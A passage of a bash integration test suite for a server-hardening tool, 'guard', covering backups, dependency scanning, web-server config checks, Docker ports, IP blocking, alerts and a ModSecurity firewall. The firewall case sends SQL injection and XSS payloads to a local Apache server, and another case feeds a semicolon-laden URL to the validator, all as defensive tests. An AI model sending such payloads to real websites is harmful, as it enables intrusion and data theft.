guard backup schedule on | grep -q "every night" || fail "schedule on"
systemctl is-enabled guard-backup.timer | grep -q enabled || fail "timer not enabled"
guard backup schedule off | grep -q "off" || fail "schedule off"
[ ! -e /etc/systemd/system/guard-backup.timer ] || fail "timer left behind"
# damage the stored data: the test must fail loudly, not pass
echo "changed" > /srv/bk-data/a.txt
guard backup run >/dev/null || fail "second run"
find /mnt/bk-repo/data -type f -exec truncate -s 0 {} +
if guard backup test >/tmp/bk-bad.out; then cat /tmp/bk-bad.out; fail "a damaged backup passed the test"; fi
guard backup status | grep -q "^test .* fail" || fail "status after damage"
guard history verify | grep -q "unbroken" || fail "history"
guard addon run remove restic || fail "remove"
echo "BK OK"
BK
  run_remote "$tmp/backup-test.sh" | tee "$REPORT/backup.txt"
  grep -q '^BK OK' "$REPORT/backup.txt" || die "backup case failed"
}

case_codewatch() {
  cat >"$tmp/codewatch-test.sh" <<'CW'
#!/bin/bash
set -u
fail() { echo "CWFAIL: $*"; exit 1; }
guard codewatch scan | grep -q "is off" || fail "scan while off"
mkdir -p /srv/proj/sub
cat > /srv/proj/package-lock.json <<'J'
{"lockfileVersion":3,"packages":{"":{"name":"app"},"node_modules/lodash":{"version":"4.17.15"}}}
J
echo "Django==2.0.0" > /srv/proj/sub/requirements.txt
guard codewatch on relative | grep -q "full folder path" || fail "relative accepted"
guard codewatch on /srv/nonexistent | grep -q "not a folder" || fail "missing folder accepted"
guard codewatch on /srv/proj | grep -q "Code watch is on" || fail "on"
guard codewatch status | grep -q "^on" || fail "status on"
out=$(guard codewatch scan); echo "$out"
echo "$out" | grep -q "lodash 4.17.15" || fail "lodash not reported"
echo "$out" | grep -qi "django 2.0.0" || fail "django not reported"
[ "$(stat -c %a /var/lib/guard/codewatch/known)" = 600 ] || fail "known mode"
guard codewatch status | grep -q "^known [1-9]" || fail "known count"
guard codewatch off | grep -q "off" || fail "off"
[ ! -e /var/lib/guard/codewatch ] || fail "results left behind"
echo "CW OK"
CW
  run_remote "$tmp/codewatch-test.sh" | tee "$REPORT/codewatch.txt"
  grep -q '^CW OK' "$REPORT/codewatch.txt" || die "codewatch case failed"
}

case_webconf() {
  cat >"$tmp/webconf-test.sh" <<'WC'
#!/bin/bash
set -u
fail() { echo "WCFAIL: $*"; exit 1; }
st() { guard check --json 2>/dev/null | python3 -c "import sys,json; d=json.load(sys.stdin); print({f['id']:f['status'] for f in d['findings']}.get('$1','missing'))"; }
[ "$(st WEB-002)" = skip ] || fail "WEB-002 should skip without a web server (got $(st WEB-002))"
DEBIAN_FRONTEND=noninteractive apt-get install -y nginx >/dev/null 2>&1 || fail "nginx install"
[ -f /etc/nginx/nginx.conf ] || fail "no nginx.conf"
echo "stock: listing=$(st WEB-002) tls=$(st WEB-003)"
cat > /etc/nginx/conf.d/bad.conf <<'N'
server {
  listen 8080;
  ssl_protocols TLSv1 TLSv1.1 TLSv1.2;
  location /files/ { autoindex on; }
}
N
[ "$(st WEB-002)" = fail ] || fail "autoindex not found"
[ "$(st WEB-003)" = fail ] || fail "old TLS not found"
rm /etc/nginx/conf.d/bad.conf
cat > /etc/nginx/conf.d/good.conf <<'N'
server {
  listen 8081;
  ssl_protocols TLSv1.2 TLSv1.3;
  autoindex off;
}
N
[ "$(st WEB-002)" = pass ] || fail "good config not pass for listing"
[ "$(st WEB-003)" = fail ] || fail "stock Ubuntu nginx.conf allows TLS 1.0/1.1 and should be reported"
sed -i "s/ssl_protocols TLSv1 TLSv1.1 TLSv1.2 TLSv1.3;/ssl_protocols TLSv1.2 TLSv1.3;/" /etc/nginx/nginx.conf
[ "$(st WEB-003)" = pass ] || fail "fixed config not pass for TLS: $(grep -rh ssl_protocols /etc/nginx)"
echo "WC OK"
WC
  run_remote "$tmp/webconf-test.sh" | tee "$REPORT/webconf.txt"
  grep -q '^WC OK' "$REPORT/webconf.txt" || die "webconf case failed"
}

case_basics() {
  cat >"$tmp/basics-test.sh" <<'BS'
#!/bin/bash
set -u
fail() { echo "BSFAIL: $*"; exit 1; }
st() { guard check --json 2>/dev/null | python3 -c "import sys,json; d=json.load(sys.stdin); print({f['id']:f['status'] for f in d['findings']}.get('$1','missing'))"; }
echo "OS-001=$(st OS-001) UPD-003=$(st UPD-003) SVC-001=$(st SVC-001) LOG-001=$(st LOG-001) TIME-001=$(st TIME-001)"
[ "$(st OS-001)" = pass ] || fail "Ubuntu 24.04 should be supported"
[ "$(st SVC-001)" = pass ] || fail "no old services expected"
touch /run/reboot-required
[ "$(st UPD-003)" = fail ] || fail "pending restart not found"
rm -f /run/reboot-required
[ "$(st UPD-003)" = pass ] || fail "restart finding did not clear"
# fake an old release inside a copy: check reads /etc/os-release, so swap it briefly
cp /etc/os-release /root/os-release.keep
v=20.04; grep -q "^ID=debian" /etc/os-release && v=10
sed -i "s/^VERSION_ID=.*/VERSION_ID=\"$v\"/" /etc/os-release
[ "$(st OS-001)" = fail ] || { cp /root/os-release.keep /etc/os-release; fail "old release not found"; }
cp /root/os-release.keep /etc/os-release
DEBIAN_FRONTEND=noninteractive apt-get install -y apache2 >/dev/null 2>&1 || fail "apache install"
echo "apache stock: listing=$(st WEB-002) tls=$(st WEB-003)"
cat > /etc/apache2/conf-enabled/guardbad.conf <<'A'
<Directory /var/www/html>
  Options Indexes FollowSymLinks
</Directory>
SSLProtocol all -SSLv3
A
[ "$(st WEB-002)" = fail ] || fail "apache Indexes not found"
[ "$(st WEB-003)" = fail ] || fail "apache old TLS not found"
sed -i 's/Options Indexes FollowSymLinks/Options -Indexes/; s/SSLProtocol all -SSLv3/SSLProtocol all -SSLv3 -TLSv1 -TLSv1.1/' /etc/apache2/conf-enabled/guardbad.conf
[ "$(st WEB-003)" = pass ] || fail "apache fixed TLS not pass"
[ "$(st ACCT-005)" = fail ] || fail "ordinary keys should not count as hardware"
sudo -u ci sh -c 'echo "sk-ssh-ed25519@openssh.com AAAAGnNrLXNzaC1lZDI1NTE5QG9wZW5zc2guY29t guard-test" >> ~/.ssh/authorized_keys'
[ "$(st ACCT-005)" = pass ] || fail "hardware key not recognised"
sudo -u ci sed -i '/guard-test$/d' /home/ci/.ssh/authorized_keys
echo "BS OK"
BS
  run_remote "$tmp/basics-test.sh" | tee "$REPORT/basics.txt"
  grep -q '^BS OK' "$REPORT/basics.txt" || die "basics case failed"
}

case_dockerports() {
  cat >"$tmp/dockerports-test.sh" <<'DP'
#!/bin/bash
set -u
fail() { echo "DPFAIL: $*"; exit 1; }
st() { guard check --json 2>/dev/null | python3 -c "import sys,json; d=json.load(sys.stdin); print({f['id']:f['status'] for f in d['findings']}.get('$1','missing'))"; }
echo "docker bin: $(command -v docker || echo none)"; guard check 2>/dev/null | grep -B1 -A3 "CONT-00" | head -20
true
command -v docker >/dev/null || DEBIAN_FRONTEND=noninteractive apt-get install -y docker.io >/dev/null 2>&1 || fail "docker install"
systemctl start docker; sleep 3
docker pull busybox >/dev/null 2>&1 || fail "pull busybox"
[ "$(st CONT-002)" = pass ] || fail "no containers should pass (got $(st CONT-002))"
docker run -d --name safe -p 127.0.0.1:6380:6379 busybox sleep 600 >/dev/null || fail "run safe"
[ "$(st CONT-002)" = pass ] || fail "loopback publish should pass"
docker run -d --name leaky -p 6379:6379 busybox sleep 600 >/dev/null || fail "run leaky"
[ "$(st CONT-002)" = fail ] || fail "public Redis port not found (got $(st CONT-002))"
guard check 2>/dev/null | grep -q "leaky" || fail "container name not shown"
docker run -d --name priv --privileged busybox sleep 600 >/dev/null || fail "run priv"
[ "$(st CONT-001)" = fail ] || fail "privileged container not found"
docker rm -f leaky priv safe >/dev/null
[ "$(st CONT-002)" = pass ] || fail "did not clear"
echo "DP OK"
DP
  run_remote "$tmp/dockerports-test.sh" | tee "$REPORT/dockerports.txt"
  grep -q '^DP OK' "$REPORT/dockerports.txt" || die "dockerports case failed"
}

case_updatecheck() {
  cat >"$tmp/updatecheck-test.sh" <<'UC'
#!/bin/bash
set -u
fail() { echo "UCFAIL: $*"; exit 1; }
guard updatecheck now | grep -q "is off" || fail "now while off"
guard updatecheck on http://example.org/v | grep -q "must start with https" || fail "http accepted"
guard updatecheck on "https://example.org/a;b" | grep -q "must start with https" || fail "odd address accepted"
guard updatecheck on https://example.org/ | grep -q "version notice is on" || fail "on"
guard updatecheck status | grep -q "^on" || fail "status"
out=$(guard updatecheck now); echo "$out"
echo "$out" | grep -q "plain version number" || fail "a web page was taken as a version"
[ "$(stat -c %a /var/lib/guard/updatecheck/url)" = 600 ] || fail "url mode"
guard updatecheck off | grep -q "off" || fail "off"
[ ! -e /var/lib/guard/updatecheck ] || fail "left behind"
echo "UC OK"
UC
  run_remote "$tmp/updatecheck-test.sh" | tee "$REPORT/updatecheck.txt"
  grep -q '^UC OK' "$REPORT/updatecheck.txt" || die "updatecheck case failed"
}

case_trapblock() {
  cat >"$tmp/trapblock-test.sh" <<'TB'
#!/bin/bash
set -u
fail() { echo "TBFAIL: $*"; exit 1; }
guard trapblock status | head -1 | grep -q '^off' || fail "starts off"
guard trapblock block 203.0.113.9 | grep -q "Turn it on first" || fail "blocked while off"
guard trapblock on | grep -q "Trap block is on" || fail "on"
guard trapblock status | head -1 | grep -q '^on' || fail "status on"
nft list table inet guard_trapblock | grep -q "ct state new" || fail "rule missing"
guard trapblock block 10.1.2.3 | grep -q "never blocks" || fail "private blocked"
guard trapblock block 127.0.0.1 | grep -q "never blocks" || fail "loopback blocked"
guard trapblock block banana | grep -q "not an address" || fail "junk accepted"
guard trapblock block 203.0.113.9 | grep -q "cannot open new connections" || fail "block failed"
guard trapblock block 2001:db8::77 | grep -q "cannot open" || fail "v6 block failed"
guard trapblock list | grep -q "203.0.113.9" || fail "not listed"
guard trapblock list | grep -q "2001:db8::77" || fail "v6 not listed"
# the ssh session of this very test must survive and the owner's address must be refused if it has a session
me=$(ss -Htn state established '( sport = :22 )' | awk '{print $4}' | head -1 | sed 's/:[0-9]*$//')
echo "my peer: $me"
guard trapblock off | grep -q "let back in" || fail "off"
nft list table inet guard_trapblock 2>/dev/null && fail "table left behind"
[ ! -e /var/lib/guard/trapblock.on ] || fail "marker left"
echo "TB OK"
TB
  run_remote "$tmp/trapblock-test.sh" | tee "$REPORT/trapblock.txt"
  grep -q '^TB OK' "$REPORT/trapblock.txt" || die "trapblock case failed"
}

case_watchalerts() {
  cat >"$tmp/watchalerts-test.sh" <<'WA'
#!/bin/bash
set -u
fail() { echo "WAFAIL: $*"; pkill -f /tmp/hook-server.py 2>/dev/null; exit 1; }
export DEBIAN_FRONTEND=noninteractive
command -v openssl >/dev/null || apt-get install -y -qq openssl >/dev/null 2>&1
command -v docker >/dev/null || fail "docker is needed for this case"
# a local https listener under a name the alert settings accept, trusted by the system
echo "127.0.0.1 alerts.example.test" >> /etc/hosts
openssl req -x509 -newkey rsa:2048 -nodes -keyout /tmp/hook.key -out /tmp/hook.crt -days 2 -subj "/CN=alerts.example.test" -addext "subjectAltName=DNS:alerts.example.test" >/dev/null 2>&1 || fail "cert"
cp /tmp/hook.crt /usr/local/share/ca-certificates/guard-hook-test.crt; update-ca-certificates >/dev/null 2>&1
cat >/tmp/hook-server.py <<'PY'
import http.server, ssl
class H(http.server.BaseHTTPRequestHandler):
    def do_POST(self):
        n = int(self.headers.get("Content-Length", 0)); b = self.rfile.read(n).decode()
        open("/tmp/hook.log", "a").write(b + "\n"); self.send_response(200); self.end_headers(); self.wfile.write(b"ok")
    def do_GET(self):
        self.send_response(200); self.end_headers(); self.wfile.write(b"99.9.9\n")
    def log_message(self, *a): pass
s = http.server.HTTPServer(("127.0.0.1", 8443), H)
c = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER); c.load_cert_chain("/tmp/hook.crt", "/tmp/hook.key")
s.socket = c.wrap_socket(s.socket, server_side=True); s.serve_forever()
PY
rm -f /tmp/hook.log; setsid python3 /tmp/hook-server.py >/dev/null 2>&1 &
sleep 2
mkdir -p /etc/guard
printf 'purpose=\nchannel=webhook\ntarget=https://alerts.example.test:8443/hook\nchat=\nevents=container,regress,guardupdate,code\n' > /etc/guard/ui-settings
curl -s https://alerts.example.test:8443/VERSION | grep -q 99.9.9 || fail "local listener not reachable over https"
# turn the opt-in features on
guard updatecheck on https://alerts.example.test:8443/VERSION | grep -q "is on" || fail "updatecheck on"
mkdir -p /srv/wa && cat > /srv/wa/package-lock.json <<'JS'
{"lockfileVersion":3,"packages":{"":{},"node_modules/lodash":{"version":"4.17.15"}}}
JS
guard codewatch on /srv/wa >/dev/null || fail "codewatch on"
rm -f /var/lib/guard/codewatch/last /var/lib/guard/codewatch/known /var/lib/guard/containers.known /var/lib/guard/regress.state /var/lib/guard/regress-base.json
# round 1: records the starting point; code watch and version notice speak because they have news
guard watch --once >/dev/null 2>&1
grep -q "newer Guard" /tmp/hook.log || { cat /tmp/hook.log; fail "version notice alert missing"; }
grep -q "known vulnerability" /tmp/hook.log || { cat /tmp/hook.log; fail "code watch alert missing"; }
grep -q "new container" /tmp/hook.log && fail "first container look must stay quiet"
[ -s /var/lib/guard/containers.known ] || [ -e /var/lib/guard/containers.known ] || fail "container baseline not written"
# round 2: a new container and a protection that stopped working
docker rm -f guardwatchtest >/dev/null 2>&1; docker run -d --name guardwatchtest busybox sleep 300 >/dev/null 2>&1 || fail "could not start a container"
touch /run/reboot-required; rm -f /var/lib/guard/regress.state
: > /tmp/hook.log
guard watch --once >/dev/null 2>&1
grep -q "new container" /tmp/hook.log || { cat /tmp/hook.log; fail "new container alert missing"; }
grep -q "guardwatchtest" /tmp/hook.log || fail "container name missing"
grep -q "protection stopped" /tmp/hook.log || { cat /tmp/hook.log; fail "regression alert missing"; }
# round 3: nothing new, nothing said
: > /tmp/hook.log
guard watch --once >/dev/null 2>&1
[ ! -s /tmp/hook.log ] || { cat /tmp/hook.log; fail "repeat alerts"; }
docker rm -f guardwatchtest >/dev/null 2>&1; rm -f /run/reboot-required
guard updatecheck off >/dev/null; guard codewatch off >/dev/null
pkill -f /tmp/hook-server.py
echo "WA OK"
WA
  run_remote "$tmp/watchalerts-test.sh" | tee "$REPORT/watchalerts.txt"
  grep -q '^WA OK' "$REPORT/watchalerts.txt" || die "watchalerts case failed"
}

case_webfw() {
  cat >"$tmp/webfw-test.sh" <<'WF'
#!/bin/bash
set -u
fail() { echo "WFFAIL: $*"; tail -20 /var/lib/guard/addons/modsecurity.log 2>/dev/null; exit 1; }
export DEBIAN_FRONTEND=noninteractive
[ ! -x /usr/sbin/apache2 ] || apt-get remove -y -qq apache2 >/dev/null 2>&1
guard addon run install modsecurity 2>&1 | grep -q "Apache is not installed" || fail "install without Apache should be refused"
guard webfw status | head -1 | grep -q '^off' || fail "status before install"
apt-get update -qq >/dev/null 2>&1; apt-get install -y -qq apache2 curl >/dev/null 2>&1 || fail "could not install apache2 for the test"
systemctl start apache2; sleep 2
[ "$(curl -s -o /dev/null -w '%{http_code}' http://127.0.0.1/)" = 200 ] || fail "apache not serving"
guard addon run install modsecurity || fail "install"
grep -q "^ok" /var/lib/guard/addons/modsecurity.result || fail "install result"
guard webfw status | head -1 | grep -q '^detect' || { guard webfw status; fail "should start in detect-only mode"; }
guard webfw status | grep -q '^rules yes' || fail "OWASP rules not found"
# detect-only: attacks are logged, not blocked
curl -s -o /dev/null "http://127.0.0.1/?id=1%27%20OR%20%271%27=%271&q=%3Cscript%3Ealert(1)%3C/script%3E"
[ "$(curl -s -o /dev/null -w '%{http_code}' "http://127.0.0.1/?id=1%27%20UNION%20SELECT%20password%20FROM%20users--")" = 200 ] || fail "detect-only blocked a request"
sleep 2
guard webfw recent | grep -qi "sql\|injection\|anomaly" || { guard webfw recent; ls -la /var/log/apache2/; fail "attack not logged"; }
# blocking
guard webfw block | grep -q "blocking mode" || fail "block"
guard webfw status | head -1 | grep -q '^block' || fail "status block"
[ "$(curl -s -o /dev/null -w '%{http_code}' "http://127.0.0.1/?id=1%27%20UNION%20SELECT%20password%20FROM%20users--")" = 403 ] || fail "attack not blocked"
[ "$(curl -s -o /dev/null -w '%{http_code}' http://127.0.0.1/)" = 200 ] || fail "normal request blocked"
# a broken Apache configuration: the change is refused and the old setting stays
echo "ThisIsNotADirective on" > /etc/apache2/conf-enabled/zz-guard-bad.conf
guard webfw detect | grep -q "put back" || fail "broken config should refuse the change"
grep -q "^SecRuleEngine On" /etc/modsecurity/modsecurity.conf || fail "old setting not restored"
rm -f /etc/apache2/conf-enabled/zz-guard-bad.conf
guard webfw detect | grep -q "detect-only mode" || fail "detect"
[ "$(curl -s -o /dev/null -w '%{http_code}' "http://127.0.0.1/?id=1%27%20UNION%20SELECT%20password%20FROM%20users--")" = 200 ] || fail "still blocking after detect"
guard addon run remove modsecurity || fail "remove"
[ ! -e /usr/lib/apache2/modules/mod_security2.so ] || fail "module left"
[ "$(curl -s -o /dev/null -w '%{http_code}' http://127.0.0.1/)" = 200 ] || fail "apache broken after removal"
guard webfw status | head -1 | grep -q '^off' || fail "status after remove"
echo "WF OK"
WF
  run_remote "$tmp/webfw-test.sh" | tee "$REPORT/webfw.txt"
  grep -q '^WF OK' "$REPORT/webfw.txt" || die "webfw case failed"
}

run_case() {
  local name=$1 fn=$2
  if [ -n "${GUARD_ONLY:-}" ] && [ "$GUARD_ONLY" != "$name" ]; then return 0; fi
  revert
  timed_case "$name" "$fn"
}

run_case ui case_ui
run_case addon case_addon
run_case watchsvc case_watchsvc
run_case tools case_tools
run_case outbound case_outbound
run_case https case_https
run_case newchecks case_newchecks
run_case auditlog case_auditlog
run_case backup case_backup
run_case codewatch case_codewatch
run_case webconf case_webconf
run_case basics case_basics
run_case dockerports case_dockerports
run_case updatecheck case_updatecheck
run_case trapblock case_trapblock
run_case watchalerts case_watchalerts
run_case webfw case_webfw
run_case keys case_keys
run_case aide case_aide
run_case personal_apply_undo case_personal_apply_undo
run_case personal_not_confirmed case_personal_not_confirmed
run_case personal_same_session_confirm case_personal_same_session_confirm
run_case docker_publish case_docker_publish
run_case password_refuse case_password_refuse
run_case ufw_refuse case_ufw_refuse
run_case module_deadman_refuse case_module_deadman_refuse
# Real reboot last (still starts from snapshot).
run_case personal_reboot case_personal_reboot

suite_end=$(date +%s)
echo "TIME[$distro] TOTAL $((suite_end - suite_start))s" | tee -a "$TIMINGS"
echo "OK [$distro] fast M2 — see $TIMINGS"
cat "$TIMINGS"
